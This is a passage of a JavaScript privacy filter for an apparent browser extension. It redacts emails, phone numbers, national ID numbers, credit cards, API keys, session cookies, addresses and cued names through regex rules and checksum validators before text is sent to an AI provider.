// pii-filter.js
//
// Local, offline redaction of personal / sensitive data. Applied in
// background.js to everything that is about to leave the browser (question,
// page text, attachments, history, and therefore web-research queries) so the
// AI provider only ever sees placeholders such as [EMAIL] or [CREDIT_CARD].
//
// Pattern based: it reliably catches structured data (keys, tokens, cards,
// emails, phones, IDs). Names are only caught when they follow a clear cue
// (e.g. "Name:", "My name is", "Dear", "姓名", "我叫", email display names).
// It is a safety net, not a guarantee.
//
// One deliberate exception (user-set): a FACT CHECK request skips this filter
// ENTIRELY. It verifies public claims, and the real values ARE the claim - a
// placeholder like [NAME#1] or [ADDRESS] can be neither searched for nor
// judged - so the question, the highlighted claim and the page text go to
// Tavily and the AI provider unfiltered (see the ASK handler in background.js,
// skipsPrivacyFilter). Name restoration (restoreNamePlaceholders) remains for
// the other search path: a web search the user EXPLICITLY asked for carries
// real names in its query ("search the web ..."), because a search about a
// public fact is useless with the name blinded. An AUTOMATIC lookup never
// restores a name - it is skipped when the question holds a name placeholder.
// Every other request type filters every field.

import { parseIPv6 } from "../url-safety.js";

import { PII_FILTER_STORAGE_KEY } from "../storage-keys.js";

export { PII_FILTER_STORAGE_KEY };

// Luhn check, iterated RIGHT to left with the doubling starting at the second
// digit from the right - the standard direction. The previous left-to-right
// loop with the first digit undoubled is only equivalent for ODD lengths: for
// 14/16/18-digit cards (16 is the mainstream Visa/Mastercard/Discover/JCB/
// UnionPay length) every doubling position was shifted by one, ~90% of valid
// cards failed the check and leaked in plaintext. Odd lengths (13/15/17/19 and
// the 9-digit SIN) keep identical results under both directions.
function luhnValid(digits) {
  let sum = 0;
  let dbl = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let d = digits.charCodeAt(i) - 48;
    if (dbl) { d *= 2; if (d > 9) d -= 9; }
    sum += d;
    dbl = !dbl;
  }
  return sum % 10 === 0;
}

// Verhoeff check (Indian Aadhaar). Tables: d = mutation, p = permutation
// (8 rows, indexed i % 8); valid when the final c is 0.
const VERHOEFF_D = [
  [0,1,2,3,4,5,6,7,8,9],[1,2,3,4,0,5,6,7,8,9],[2,3,4,0,1,5,6,7,8,9],[3,4,0,1,2,5,6,7,8,9],
  [4,0,1,2,3,5,6,7,8,9],[5,6,7,8,9,0,1,2,3,4],[6,7,8,9,0,1,2,3,4,5],[7,8,9,0,1,2,3,4,5,6],
  [8,9,0,1,2,3,4,5,6,7],[9,0,1,2,3,4,5,6,7,8],
];
const VERHOEFF_P = [
  [0,1,2,3,4,5,6,7,8,9],[1,5,7,6,2,8,3,0,9,4],[5,8,0,3,7,9,6,1,4,2],[8,9,1,6,0,4,3,5,2,7],
  [9,4,5,3,1,2,6,8,7,0],[4,2,8,6,5,7,3,9,0,1],[2,7,9,3,8,0,6,4,1,5],[7,0,4,6,9,1,3,2,5,8],
];
function verhoeffValid(digits) {
  let c = 0;
  const rev = [...digits].reverse();
  for (let i = 0; i < rev.length; i++) c = VERHOEFF_D[c][VERHOEFF_P[i % 8][Number(rev[i])]];
  return c === 0;
}

// Taiwan national ID: one regional letter (two-digit code below) + 9 digits,
// weighted checksum 1,9,8,7,6,5,4,3,2,1,1 over the resulting 11 digits.
const TW_ID_LETTER_CODE = { A:10,B:11,C:12,D:13,E:14,F:15,G:16,H:17,I:34,J:18,K:19,L:20,M:21,N:22,O:35,P:23,Q:24,R:25,S:26,T:27,U:28,V:29,W:32,X:30,Y:31,Z:33 };
function twIdValid(id) {
  const code = TW_ID_LETTER_CODE[id[0]];
  if (code === undefined) return false;
  const digits = String(code) + id.slice(1);
  const weights = [1,9,8,7,6,5,4,3,2,1,1];
  let sum = 0;
  for (let i = 0; i < 11; i++) sum += Number(digits[i]) * weights[i];
  return sum % 10 === 0;
}

// Spanish DNI/NIE: 8 digits (NIE: X/Y/Z stand for 0/1/2 followed by 7 digits)
// plus the letter of "TRWAGMYFPDXBNJZSQVHLCKE" at number % 23.
const DNI_LETTERS = "TRWAGMYFPDXBNJZSQVHLCKE";
function dniValid(body, letter) {
  const n = Number(body.replace(/[XYZ]/, (ch) => String("XYZ".indexOf(ch))));
  return Number.isSafeInteger(n) && DNI_LETTERS[n % 23] === letter.toUpperCase();
}

// Japanese My Number: 12 digits, check digit = 0 when r <= 1 else 11 - r,
// where r = (first 11 digits x weights 6,5,4,3,2,7,6,5,4,3,2) mod 11.
function myNumberValid(digits) {
  const P = [6,5,4,3,2,7,6,5,4,3,2];
  let sum = 0;
  for (let i = 0; i < 11; i++) sum += Number(digits[i]) * P[i];
  const r = sum % 11;
  const check = r <= 1 ? 0 : 11 - r;
  return check === Number(digits[11]);
}

// French NIR: 15 digits (sex 1/2, year, month 01-12/20/62/63, ...) whose last
// two digits are the key 97 - (first 13 as a number) mod 97.
function nirValid(digits) {
  if (!/^[12]\d{14}$/.test(digits)) return false;
  if (!/^(?:0[1-9]|1[0-2]|20|62|63)/.test(digits.slice(3, 5))) return false;
  const key = 97n - (BigInt(digits.slice(0, 13)) % 97n);
  return Number(key) === Number(digits.slice(13));
}

const NAME_WORD = "\\p{Lu}[\\p{L}\\p{M}'’-]{1,24}";
const NAME_SEQ = `${NAME_WORD}(?:\\s+${NAME_WORD}){0,3}`;
// Greetings ("Hello World", "Hi Everyone", "Dear Customer Support Team") are
// followed by a capitalised word far more often than by a person's name. Only
// one or two capitalised words are taken, and a group word is left alone.
const NAME_SEQ_SHORT = `${NAME_WORD}(?:\\s+${NAME_WORD})?`;
const GENERIC_GREETING_TARGETS = new Set([
  "all", "everyone", "everybody", "there", "world", "team", "folks", "guys", "friends", "sir", "madam",
  "customer", "customers", "support", "user", "users", "admin", "administrator", "developer", "developers",
  "colleagues", "students", "reader", "readers", "hiring", "recruiter", "service", "sales", "help",
  // Famous brand / product / assistant names: "Hi Google" addresses a company,
  // not a person. Bounded to household names on purpose.
  "google", "microsoft", "apple", "amazon", "meta", "facebook", "instagram", "whatsapp", "netflix",
  "openai", "chatgpt", "gemini", "claude", "copilot", "alexa", "siri", "bing", "github", "stackoverflow",
  "reddit", "youtube", "linkedin", "tiktok", "spotify", "slack", "zoom", "linux", "ubuntu", "android",
  "iphone", "wikipedia",
]);
const isGenericTarget = (word) => GENERIC_GREETING_TARGETS.has(String(word).toLowerCase());
// Date of birth: only the date right after a birth label is redacted (the label
// stays, so the model still sees "Date of birth: [DATE_OF_BIRTH]"). A bare date
// is never touched - without the label it is usually an ordinary date.
const DOB_MONTH = "(?:jan(?:uary)?|feb(?:ruary)?|mar(?:ch)?|apr(?:il)?|may|june?|july?|aug(?:ust)?|sep(?:t(?:ember)?)?|oct(?:ober)?|nov(?:ember)?|dec(?:ember)?)";
const DOB_DATE = [
  "\\d{4}[-/.]\\d{1,2}[-/.]\\d{1,2}", // 1985-03-12, 1985/03/12, 1985.03.12
  "\\d{1,2}[-/.]\\d{1,2}[-/.]\\d{2,4}", // 03/12/1985, 12-03-1985
  `${DOB_MONTH}\\.?\\s+\\d{1,2}(?:st|nd|rd|th)?,?\\s+\\d{4}`, // March 12, 1985
  `\\d{1,2}(?:st|nd|rd|th)?\\s+(?:of\\s+)?${DOB_MONTH}\\.?,?\\s+\\d{4}`, // 12 March 1985
  "\\d{4}\\s?年\\s?\\d{1,2}\\s?月(?:\\s?\\d{1,2}\\s?[日号])?", // 1985年3月12日
].join("|");
// \b only guards the English labels: the Chinese ones sit next to other Chinese
// characters, where \b never matches.
const DOB_LABEL = "(?:\\b(?:date[\\s_-]*of[\\s_-]*birth|birth[\\s_-]*date|birthday|d\\.?o\\.?b|born(?:\\s+on)?)\\b\\.?|出生日期|出生年月日|出生年月|出生时间|生日|出生于|出生)";
// Common Chinese surnames: "<surname>先生/女士/老师..." is a name, "产品经理" is not.
const CN_SURNAMES = "王李张刘陈杨黄赵吴周徐孙马朱胡郭何高林罗郑梁谢宋唐许韩冯邓曹彭曾萧田董袁潘于蒋蔡余杜叶程苏魏吕丁任沈姚卢姜崔钟谭陆汪范金石廖贾夏韦付方白邹孟熊秦邱江尹薛闫段雷侯龙史陶黎贺顾毛郝龚邵万钱严覃武戴莫孔向汤";
// An organisation or department after a label ("客户：华为技术有限公司",
// "联系人：技术支持部") is not a person, just as "Client: Acme Corp" is not (see
// GENERIC_NAME_WORDS). Bounded on purpose, like that list: only a run of Chinese
// characters that ENDS in one of these words is left alone, so a name followed
// by any separator ("姓名：张三伟，电话") or a plain 2-5 character name is
// unaffected. The single-character endings (部 局 厅 处 院 馆 厂 店) also need three
// characters before them: "王大店" is not worth the leak, "销售部" stays redacted.
const CN_ORG_WORDS = [
  "公司", "集团", "企业", "银行", "支行", "分行", "总部", "大学", "学院", "学校", "医院", "研究院", "研究所", "事务所",
  "协会", "委员会", "基金会", "工作室", "科技", "部门", "办公室", "工厂", "商店", "超市", "酒店", "饭店", "药店", "书店",
  "中心", "政府", "法院", "检察院", "派出所",
];
const CN_ORG_RE = new RegExp(`(?:${CN_ORG_WORDS.join("|")})$|^[一-龥]{3,}[部局厅处院馆厂店]$`);
// A run of Han characters after a person label that reads as a SENTENCE about
// someone ("客户：张三任职于华为公司") used to be exempted WHOLE by the
// organization rule whenever it happened to end in an organization word - the
// person's name leaked verbatim. These markers give a sentence away: multi-
// character verbs and prepositions that never occur inside an organization
// name, plus the single-character ones (于 在 去 往 至 了) only when a Han
// character precedes them, so an organization or a name whose FIRST character
// is one of them ("于氏集团") keeps its old treatment.
const CN_PROSE_RE = /任职|毕业|就读|曾任|担任|现任|供职|就职|加入|离开|来自|调入|调往|调至|调到|进修|报名|[\u4e00-\u9fa5](?:于|在|去|往|至|了)/;
// First-character class of a Han value after a Chinese/Japanese person label
// (see the two label rules below): a value that does not start with one of
// these characters went through the Latin branch instead.
const CJK_VALUE_START_RE = /^[一-龥·]/u;
const JAPANESE_VALUE_RE = /^[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}ー々]/u;
// A person's name is never longer than this (with its middle dot); a longer run
// after the label is a phrase, and only its first CN_NAME_MAX characters are taken.
const CN_NAME_MAX = 5;


// ---------- helpers for the rules below ----------

// Words that make a capitalised sequence a role / mailbox / group rather than a
// person ("Customer Support Team <help@x.com>", "Contact: Support Team").
const GENERIC_NAME_WORDS = new Set([
  "support", "team", "service", "services", "sales", "help", "helpdesk", "desk", "admin", "administrator",
  "info", "billing", "customer", "customers", "noreply", "no-reply", "notifications", "notification",
  "department", "dept", "office", "staff", "hr", "marketing", "accounts", "account", "security", "press",
  "newsletter", "updates", "system", "robot", "bot", "group", "committee", "company", "inc", "ltd", "llc",
  // Organization suffixes ("Client: Acme Corp") and technology words
  // ("Name: Python") introduce a company or a product, not a person.
  "corp", "corporation", "gmbh", "co",
  "python", "java", "javascript", "typescript", "ruby", "rust", "golang", "swift", "kotlin", "perl", "php",
  "linux", "unix", "windows", "macos", "android", "docker", "kubernetes", "terraform", "react", "vue",
  "angular", "node", "html", "css", "sql", "mongodb", "postgresql", "mysql", "sqlite", "redis",
]);
// Famous "title + word" phrases that are brands or films, not people. Checked
// on the FIRST word after the title only, and bounded on purpose: "Dr. Smith"
// must keep redacting.
const TITLE_BRAND_WORDS = new Set(["pepper", "who", "no"]);
// Words that precede a name in running text but are not part of it.
const NAME_LEAD_WORDS = new Set([
  "please", "contact", "email", "e-mail", "mail", "from", "to", "cc", "bcc", "send", "sent", "reply", "ask",
  "write", "attn", "attention", "regards", "thanks", "thank", "forward", "fwd", "re", "by", "via", "the",
]);
// Splits a matched capitalised sequence into [lead words kept as-is, name part]; the
// name part is null when it is generic (a role or group) or empty.
function splitNameSeq(seq) {
  const words = seq.split(/\s+/);
  let i = 0;
  while (i < words.length - 1 && NAME_LEAD_WORDS.has(words[i].toLowerCase())) i++;
  const rest = words.slice(i);
  if (!rest.length || rest.some((w) => GENERIC_NAME_WORDS.has(w.toLowerCase()) || NAME_LEAD_WORDS.has(w.toLowerCase()))) return null;
  return { lead: words.slice(0, i), name: rest.join(" ") };
}

// A "Name:" label that itself names a non-person thing ("Product Name:",
// "Brand Name:", "File Name:") introduces a value, not a person. When one of
// these words sits directly before the cue, the value stays. Person-plausible
// qualifiers ("Customer Name:", "User Name:") still redact.
const NON_PERSON_LABEL_RE = /(?:\b(?:product|brand|file|company|project|domain|host|server|variable|function|package|module|database|table|column|font|channel|sheet|workbook|app|application|bot|repo|repository|image|container|bucket|class|type|param|parameter|field|pet|network|printer|device|album|playlist|store|shop|item|article|post|page|site|website|blog|newsletter|dataset|schema|template|theme|folder|directory|archive|enum|struct|component|extension|plugin|script|service|endpoint|report|chart|graph|metric|event|session|build|release|version)\s+)$/i;
// The test above is anchored at the END of what it is given, and the longest
// qualifier word is 11 characters, so only the text right before the cue
// matters. It is therefore run on a short window, never on the whole prefix
// of the document: slicing and re-testing the full prefix for every "Name:"
// match made the rule quadratic in the number of matches (480k characters of
// "Name:" lines took ~6 s of synchronous time in the service worker). Same
// idea as the 14-character window of the IPv4 "Version 1.2.3.4" check.
const NON_PERSON_LABEL_WINDOW = 40;

// A label word that is really a code identifier: "client = Client(api_key)",
// "author = Author.objects.get(pk=1)", "client = Client::new()", "client: Client".
// Its "value" is then a class that is called, reached into or scoped - a SINGLE
// capitalised token followed IMMEDIATELY (no space) by "(", "::" or ".name", the
// label itself written like a variable (lower-case initial) - or a type that
// merely repeats its label. A person's name is none of these: "Contact: John
// Smith (john@x.com)" has a space and two words, "Contact: Alice(VIP)" has a
// capitalised label, "Name: John.Smith" goes on with a capital, and nobody is
// called "Client". Redacting the class left the user's code unreadable to the
// model ("client = [NAME#1](api_key)") and, for "patient = Patient(...)", took
// the class while a real name inside the call went by. Only the next two
// characters are looked at: no slice of the document's remainder (see the
// window note above).
const CODE_CONTINUATION_RE = /^(?:\(|::|\.[a-z_$])/;
function isCodeValue(head, seq, whole, end) {
  if (/\s/.test(seq)) return false;
  if (/^[a-z]/.test(head) && CODE_CONTINUATION_RE.test(whole.slice(end, end + 2))) return true;
  return seq.toLowerCase() === head.replace(/\s*[:=]\s*$/, "").toLowerCase();
}

// Is `value` (right after a key such as "password:" or "SECRET_KEY=") a secret,
// as opposed to ordinary text ("required", "4096", "<your key>")?
const NOT_A_SECRET_RE = /^(?:\[[A-Z_]+(?:#\d+)?\]|<[^>]*>|\$\{?[\w.:-]+\}?|%[\w.]+%|\{\{.*\}\}|x{3,}|\*{3,}|•+|\.{3,}|-{3,}|_{3,})$/i;
// Only a value made of letters / _ / - around such a word is a placeholder
// ("your_api_key_here"); a real-looking value that merely contains "example"
// (AWS's documented sample key) is still treated as a secret.
const PLACEHOLDER_WORD_RE = /^[a-z_-]*(?:your|example|placeholder|changeme|dummy|sample|redacted|masked|replace|insert|enter|todo|tbd)[a-z_-]*$/i;
const NOT_A_SECRET_WORDS = new Set([
  "required", "optional", "none", "null", "nil", "undefined", "true", "false", "yes", "no", "empty", "missing",
  "invalid", "incorrect", "wrong", "hidden", "masked", "unknown", "default", "string", "number", "text",
  "boolean", "object", "env", "enabled", "disabled", "expired", "valid", "set", "unset", "n/a", "na",
  "mandatory", "forgotten", "reset", "change", "changed", "protected", "secure", "strong", "weak", "length",
  "limit", "count", "type", "value", "key", "token", "password", "secret",
]);
const CJK_ONLY_RE = /^[぀-ヿ㐀-鿿가-힯]+$/;
function looksLikeSecret(raw, passwordLike) {
  const v = String(raw).trim();
  if (v.length < 4) return false;
  if (NOT_A_SECRET_RE.test(v) || PLACEHOLDER_WORD_RE.test(v)) return false;
  if (NOT_A_SECRET_WORDS.has(v.toLowerCase().replace(/[.,!]+$/, ""))) return false;
  if (CJK_ONLY_RE.test(v)) return false;
  if (passwordLike) return true; // a password-style label is strong evidence: any non-placeholder value
  const hasLetter = /[A-Za-z]/.test(v);
  const hasDigit = /\d/.test(v);
  if (v.length >= 8 && hasLetter && hasDigit) return true;
  if (v.length >= 20 && !/^[A-Za-z]+$/.test(v)) return true;
  if (v.length >= 32 && /^[A-Za-z0-9+/=_-]+$/.test(v)) return true;
  return false;
}

// key = value where the key NAME contains secret / token / password / api key ...
// (SECRET_KEY, AWS_SECRET_ACCESS_KEY, db_password, "X-Api-Key", client_secret).
// Whole-identifier match, so "tokenizer" and "max_tokens" are not keys.
const SECRET_KEY_NAME = String.raw`(?<![\w.-])[\w.-]*?(?:secret|token|passw(?:or)?d|pwd|passphrase|api[ _-]?key|private[ _-]?key|access[ _-]?key|credentials?)(?:[_-]?(?:access|key|value|string|id|hash|base)){0,3}(?![\w-])|密码|口令|密钥`;
const PASSWORD_LIKE_KEY_RE = /passw|pwd|passphrase|密码|口令/i;
// The bare-value class excludes & [ ] (like the URL-query rule below): without
// that, "?token=abc&page=2" swallowed the rest of the query string as one
// secret, hiding the harmless parameters from the model. It also stops at
// full-width CJK punctuation, so "密码：X，Y" redacts only X and the model
// still sees Y (real secrets are ASCII tokens; the surrounding prose is not).
const SECRET_KV_RE = new RegExp(`(${SECRET_KEY_NAME})(["']?\\s*[:=：]\\s*)(?:"([^"\\r\\n]{1,200})"|'([^'\\r\\n]{1,200})'|([^\\s"',;&\\[\\]，；、。：（）？！]+))`, "gi");
function redactSecretKeyValue(m, key, sep, dq, sq, bare) {
  const value = dq ?? sq ?? bare;
  if (value === undefined || !looksLikeSecret(value, PASSWORD_LIKE_KEY_RE.test(key))) return m;
  // A value that is/contains an earlier rule's numbered placeholder (the JWT
  // rule may already have produced "[JWT#1]") must never be re-redacted:
  // replacing it would destroy the placeholder, orphan its value mapping and
  // sever the placeholder→value restoration (the round-6 corruption class).
  if (/\[[A-Z_]+#\d+\]/.test(value)) return m;
  const q = dq !== undefined ? '"' : sq !== undefined ? "'" : "";
  return `${key}${sep}${q}[SECRET]${q}`;
}

// Session cookies and CSRF values are credentials too.
const COOKIE_NAME = String.raw`(?:PHPSESSID|JSESSIONID|ASP\.NET_SessionId|connect\.sid|session[_-]?id|sess[_-]?id|session[_-]?token|session|sid|csrf[_-]?token|csrftoken|xsrf[_-]?token|remember[_-]?(?:me|token)|__Host-[\w-]+|__Secure-[\w-]+)`;
const COOKIE_KV_RE = new RegExp(`((?<![\\w.-])${COOKIE_NAME}\\s*[=:]\\s*["']?)([A-Za-z0-9%._~+/=-]{8,})`, "gi");
// A Cookie(-2)/Set-Cookie header VALUE is credential-shaped when it is one or
// more name=value pairs ("; "-separated, Set-Cookie's attribute tail without
// an "=" allowed): a prose line like "Cookie: This dough needs chilling" has
// no pair and must stay ordinary text (round-17 #11).
const COOKIE_VALUE_SHAPE_RE = /^\s*[^;\s=]+=[^;]*(?:;\s*[^;\s=]+(?:=[^;]*)?)*\s*$/;

// IPv6 (any text shape: full, ::-compressed, with an IPv4 tail or zone id).
const IPV6_CANDIDATE_RE = /(?<![\w:.])(?:[0-9A-Fa-f]{0,4}:){2,7}(?:[0-9A-Fa-f]{1,4}|(?:\d{1,3}\.){3}\d{1,3})?(?:%[\w.-]+)?(?![\w:]|\.\d)/g;
function redactIPv6(m) {
  if (m.length < 6) return m;
  const groups = parseIPv6(m.replace(/%.*$/, ""));
  if (!groups) return m; // "10:30:45", "std::string" ... are not addresses
  // A real address has a longer group (fe80, 2001, db8 ...) or many groups; this
  // keeps "12:30::" and similar time / scope-like text out.
  const written = m.replace(/%.*$/, "").split(":").filter(Boolean);
  if (!written.some((g) => g.length >= 3) && written.length < 5) return m;
  if (groups.slice(0, 7).every((g) => g === 0) && groups[7] <= 1) return m; // :: and ::1 identify nobody
  return "[IP_ADDRESS]";
}

// Phone numbers written with a cue word, in any digit grouping.
const PHONE_CUE = String.raw`(?:\b(?:phone|tel|telephone|mobile|cell(?:phone)?|fax|whatsapp|call\s+(?:me|us)(?:\s+(?:at|on))?|reach\s+(?:me|us)\s+(?:at|on)|(?:my|our)\s+(?:phone\s+|mobile\s+)?number\s+is)(?:\s*(?:number|no\.?|#))?|电话|手机号?|联系电话|联系方式)`;
const CUED_PHONE_RE = new RegExp(`(${PHONE_CUE}\\s*(?:[:=：]\\s*)?)(\\+?\\(?\\d[\\d ()\\-.]{7,18}\\d)(?![\\d])`, "gi");
function redactCuedPhone(m, cue, number) {
  const digits = number.replace(/\D/g, "");
  return digits.length >= 9 && digits.length <= 15 ? `${cue}[PHONE]` : m;
}
// A bare, strictly valid North American number (area code and exchange start
// with 2-9). Skipped when it sits next to an order / reference style label.
const NANP_CONTEXT_SKIP_RE = /(?:\b(?:order|invoice|ref|reference|tracking|account|acct|serial|sku|isbn|ticket|case|transaction|txn|confirmation|code|id|no)\b[^\n]{0,16}|#\s*)$/i;
function redactBareNanp(m, offset, whole) {
  return NANP_CONTEXT_SKIP_RE.test(whole.slice(Math.max(0, offset - 28), offset)) ? m : "[PHONE]";
}

// Street addresses: "123 Main Street, Springfield, IL 62704", "350 5th Ave Apt 4B".
const STREET_WORD = String.raw`(?:\d{1,3}(?:st|nd|rd|th)|[A-Z][\w'’.-]*)`;
const STREET_SUFFIX = "Street|St|Avenue|Ave|Road|Rd|Boulevard|Blvd|Lane|Ln|Drive|Dr|Court|Ct|Way|Place|Pl|Terrace|Ter|Highway|Hwy|Parkway|Pkwy|Square|Sq|Circle|Cir|Alley|Trail";
const CITY_WORDS = String.raw`[A-Z][A-Za-z.'’-]+(?:\s+[A-Z][A-Za-z.'’-]+){0,2}`;
const US_ADDRESS_RE = new RegExp(
  String.raw`\b\d{1,6}(?:-\d{1,6})?\s+(?:(?:N|S|E|W|NE|NW|SE|SW|North|South|East|West)\.?\s+)?(?:${STREET_WORD}\s+){1,3}(?:${STREET_SUFFIX})\b\.?` +
  String.raw`(?:,?\s+(?:Apt|Apartment|Suite|Ste|Unit|Floor|Fl)\.?\s*#?[\w-]+)?` +
  String.raw`(?:,\s*${CITY_WORDS},\s*[A-Z]{2}(?:\s+\d{5}(?:-\d{4})?)?)?`,
  "g"
);
// Chinese street addresses: region words, then a street and a number, e.g.
// 北京市朝阳区建国路88号3号楼502室.
//
// A region group is a name of 2-9 characters plus a region word, and up to four
// groups follow one another. A run of Han characters can be cut into groups in
// many ways; written as plain nested quantifiers the engine tried all of them at
// every start position whenever no street followed (16,000 区 took 2.5 s, 60,000
// about 10 s, and a page is read up to 120,000 characters). So each group is
// matched inside a lookahead and consumed through a back-reference, which makes
// it atomic: once a group is taken it is not cut again. Two cuts are offered for
// every group, the longest span first and then the shortest. The longest alone
// is not enough when region words stand next to each other: in 济南市市中区 it
// ends the first group at the second 市, and 中区 can no longer be a group, so
// the match would start a few characters late and leave the first characters of
// the address in the clear. The matches are the old pattern's (see
// scripts/test-pii-cn-address.mjs), apart from rare chains of three or more
// groups, where a match can start a few characters later and still ends in the
// same place.
const CN_REGION_WORD = "(?:省|自治区|特别行政区|市|区|县|镇|乡)";
const CN_REGION_GROUP = String.raw`(?:(?=([一-龥]{2,9}${CN_REGION_WORD}))\1|(?=([一-龥]{2,9}?${CN_REGION_WORD}))\2)`;
const CN_ADDRESS_RE = new RegExp(
  String.raw`${CN_REGION_GROUP}{1,4}[一-龥\d]{0,12}?(?:路|街|大道|巷|弄|胡同)\d{1,5}(?:号|號)?(?:[一-龥\d-]{0,12}?(?:栋|幢|号楼|单元|室|楼|层|座))*`,
  "g"
);
// Cheap test run before the rule: it needs a street word directly followed by a
// digit. A bare street character is no use - 道 and 同 are in almost every
// Chinese text ("知道", "同意").
const CN_ADDRESS_GUARD_RE = /[路街道巷弄同]\d/;

// Each rule: [regex, replacement | function]. Order matters (specific first).
const RULES = [
  // --- secrets / keys ---
  [/-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?(?:-----END [A-Z ]*PRIVATE KEY-----|$)/g, "[PRIVATE_KEY]"],
  [/\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\b/g, "[JWT]"],
  [/\b(?:AKIA|ASIA)[0-9A-Z]{16}\b/g, "[API_KEY]"],
  [/\bAIza[0-9A-Za-z_-]{35}\b/g, "[API_KEY]"],
  [/\bgh[pousr]_[A-Za-z0-9]{30,}\b/g, "[API_KEY]"],
  [/\bgithub_pat_[A-Za-z0-9_]{40,}\b/g, "[API_KEY]"],
  [/\bxox[abprs]-[A-Za-z0-9-]{10,}\b/g, "[API_KEY]"],
  [/\b(?:sk|pk|rk)_(?:live|test)_[A-Za-z0-9]{16,}\b/g, "[API_KEY]"],
  // `sk-` covers OpenAI, Anthropic (sk-ant-), project keys (sk-proj-) and any
  // other vendor's hyphenated variant, because the body class accepts hyphens.
  [/\bsk-(?:ant-|proj-)?[A-Za-z0-9_-]{20,}\b/g, "[API_KEY]"],
  [/\bgsk_[A-Za-z0-9]{20,}\b/g, "[API_KEY]"],
  [/\btvly-[A-Za-z0-9_-]{16,}\b/g, "[API_KEY]"],
  // Developer-platform tokens with a fixed prefix: HuggingFace (hf_), npm
  // (npm_), Replicate (r8_), GitLab (glpat-), Google OAuth access tokens
  // (ya29.; service accounts get ya29.c.<body>, hence the optional "c."), PyPI
  // (pypi-), xAI (xai-), Perplexity (pplx-), DigitalOcean (dop_v1_), Mailgun
  // (key- + 32 hex). Case-sensitive on purpose: the prefixes are lower-case.
  [/\b(?:hf|npm|r8)_[A-Za-z0-9]{30,}\b/g, "[API_KEY]"],
  [/\bglpat-[A-Za-z0-9_-]{20,}\b/g, "[API_KEY]"],
  [/\bya29\.(?:c\.)?[A-Za-z0-9_-]{30,}\b/g, "[API_KEY]"],
  [/\bpypi-[A-Za-z0-9_-]{40,}\b/g, "[API_KEY]"],
  [/\b(?:xai|pplx)-[A-Za-z0-9]{30,}\b/g, "[API_KEY]"],
  [/\bdop_v1_[a-f0-9]{64}\b/g, "[API_KEY]"],
  [/\bkey-[0-9a-f]{32}\b/g, "[API_KEY]"],
  // More vendor-prefixed tokens (round-17 review, bare-paste leak report):
  // Shopify (shpat_ admin API, shpss_, shpca_, shppa_, shpvt_ - all 32 hex),
  // Supabase secret keys (sb_secret_; the sb_publishable_ keys are public by
  // design), Notion integration tokens (legacy secret_ + 30+ alnum, current
  // ntn_), Linear API keys (lin_api_) and Square access tokens (EAAA + base62).
  // Case-sensitive on purpose, like the prefixes above; the length gates keep
  // prose like "secret_recipe_of_the_house" or "EAAAs" ordinary text.
  [/\bshp(?:at|ss|ca|pa|vt)_[0-9a-f]{32}\b/g, "[API_KEY]"],
  [/\bsb_secret_[A-Za-z0-9_-]{20,}\b/g, "[API_KEY]"],
  [/\bsecret_[A-Za-z0-9]{30,}\b/g, "[API_KEY]"],
  [/\bntn_[A-Za-z0-9]{30,}\b/g, "[API_KEY]"],
  [/\blin_api_[A-Za-z0-9]{32,}\b/g, "[API_KEY]"],
  [/\bEAAA[a-zA-Z0-9_-]{30,}\b/g, "[API_KEY]"],
  // Service-specific credentials with canonical shapes: Slack and Discord
  // incoming-webhook URLs, a SendGrid API key, a Telegram bot token.
  [/https:\/\/hooks\.slack\.com\/services\/T[A-Za-z0-9]+\/B[A-Za-z0-9]+\/[A-Za-z0-9]+/g, "[API_KEY]"],
  [/https:\/\/discord(?:app)?\.com\/api(?:\/v\d+)?\/webhooks\/\d{5,25}\/[A-Za-z0-9_-]{20,}/g, "[API_KEY]"],
  [/\bSG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}\b/g, "[API_KEY]"],
  [/\b\d{8,10}:[A-Za-z0-9_-]{35}\b/g, "[API_KEY]"],
  [/\b(Bearer|Basic)\s+[A-Za-z0-9._~+\/=-]{16,}/gi, "$1 [TOKEN]"],
  // Cookie headers carry session ids: the whole header value is a credential.
  // Skipped when the value already contains a numbered placeholder from an
  // earlier rule: blanking the whole header with an unnumbered [COOKIE] would
  // sever that placeholder's mapping (its value became unrecoverable) - the
  // earlier rule already redacted exactly the sensitive part.
  [/^([ \t]*(?:Set-)?Cookie2?[ \t]*:[ \t]*)(?!\[COOKIE)(?![^:\n]*\[[A-Z_]+(?:#\d+)?\])(\S.*)$/gim, (m, head, value) => {
    if (/^\[[A-Z_]+(?:#\d+)?\]$/.test(value.trim())) return m;
    return COOKIE_VALUE_SHAPE_RE.test(value) ? `${head}[COOKIE]` : m;
  }],
  // Session cookie / CSRF values outside a Cookie header (sessionid=..., csrftoken=...).
  // A pure-digit value of 8+ characters is a session credential too - it has
  // no letter, so looksLikeSecret alone let it through (round-17 #12).
  [COOKIE_KV_RE, (m, head, value) => (looksLikeSecret(value, false) || /^\d{8,}$/.test(value) ? `${head}[COOKIE]` : m)],
  // key = value where the key NAME contains secret / token / password / api key
  // (SECRET_KEY=..., AWS_SECRET_ACCESS_KEY=..., "password": "...") and the value
  // looks like a secret: "Password: required" and "max token: 4096" stay.
  [SECRET_KV_RE, redactSecretKeyValue],
  // secrets inside URL query strings. The value class also excludes brackets:
  // a value that is/contains an earlier rule's placeholder (e.g. "?token=[JWT#1]",
  // where the "#" would additionally truncate the match) must be left alone -
  // replacing part of it produced corrupted output like "[SECRET]#1]" and
  // broke the placeholder→value mapping.
  // The parameter name may carry a vendor prefix (X-Amz-Signature,
  // X-Amz-Security-Token, X-Amz-Credential, X-Goog-Signature, x-api-key): a
  // presigned URL's signature is a bearer credential for the object. The bare
  // names "key" and "auth" stay anchored right after ?/& - letting them take a
  // prefix too would also catch ordinary parameters such as "turkey=".
  [/([?&](?:[\w-]*?(?:api[_-]?key|token|sig|signature|secret|password|pwd|credential)|key|auth)=)[^&\s#\[\]]+/gi, "$1[SECRET]"],
  // user:pass@host
  [/(?<![a-z0-9+.-])([a-z][a-z0-9+.-]*:\/\/)[^\s\/:@]+:[^\s\/@]+@/gi, "$1[CREDENTIALS]@"],

  // --- contact ---
  // The lookbehind makes the scan linear: without it a long run of letters / dots
  // with no "@" (minified code, base64) is re-scanned from every position.
  // \p{L}/\p{N} cover accented and IDN addresses (josé@exämple.com) that the
  // ASCII-only class silently let through.
